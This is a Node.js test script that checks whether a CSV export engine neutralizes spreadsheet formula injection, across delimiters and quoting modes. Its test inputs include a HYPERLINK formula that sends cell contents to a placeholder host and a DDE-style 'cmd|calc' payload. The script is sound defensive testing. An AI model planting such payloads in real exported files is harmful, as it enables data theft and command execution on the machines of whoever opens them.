#!/usr/bin/env node
// A cell that starts like a formula is stored as text in every CSV export, also when a mapping profile
// puts every cell in quotes: spreadsheets evaluate quoted formulas as well.
import assert from 'node:assert/strict';
import {
  MAPPING_PROFILE_SCHEMA_VERSION,
  renderMappingProfileCsv,
  validateMappingProfile,
} from '../src/export/mapping-profile-engine.js';
import { threatMatrixToDelimitedText } from '../src/export/threat-risk-matrix.js';
import { parseCsv } from './lib/parse-csv.mjs';

const PAYLOADS = [
  '=HYPERLINK("https://example.invalid/?"&A2,"Klick")',
  '+1+cmd|calc',
  '-2+3|x',
  '@SUM(A1:A9)',
  '\t=1+1',
];
for (const quoteAll of [false, true]) {
  for (const delimiter of [';', ',', '\t']) {
    for (const value of PAYLOADS) {
      const checked = validateMappingProfile({
        schemaVersion: MAPPING_PROFILE_SCHEMA_VERSION,
        profileId: 'x-test',
        label: 'x',
        module: 'euAiAct',
        targetKind: 'csv',
        csv: { delimiter, quoteAll },
        json: {},
        targetSchema: [
          { name: 'a', type: 'string' },
          { name: 'b', type: 'string' },
        ],
        bindings: {
          a: { from: 'const', value, pipeline: [], fallback: '' },
          b: { from: 'const', value: 'ok', pipeline: [], fallback: '' },
        },
      });
      assert.ok(checked.ok, JSON.stringify(checked.errors));
      const { csv } = renderMappingProfileCsv(checked.normalized, {});
      const row = parseCsv(csv, checked.normalized.csv.delimiter)[1];
      const label = `${JSON.stringify(value)} quoteAll=${quoteAll} delimiter=${JSON.stringify(delimiter)}`;
      assert.equal(row.length, 2, label);
      assert.ok(row[0].startsWith("'"), label);
      assert.equal(row[1], 'ok', label);
    }
  }
}
for (const value of PAYLOADS) {
  const text = threatMatrixToDelimitedText({ headers: ['a', 'b'], rows: [[value, 'ok']] });
  assert.ok(parseCsv(text, ';')[1][0].startsWith("'"), value);
}
console.log('CSV: formulas are neutralized with and without quoting every cell.');
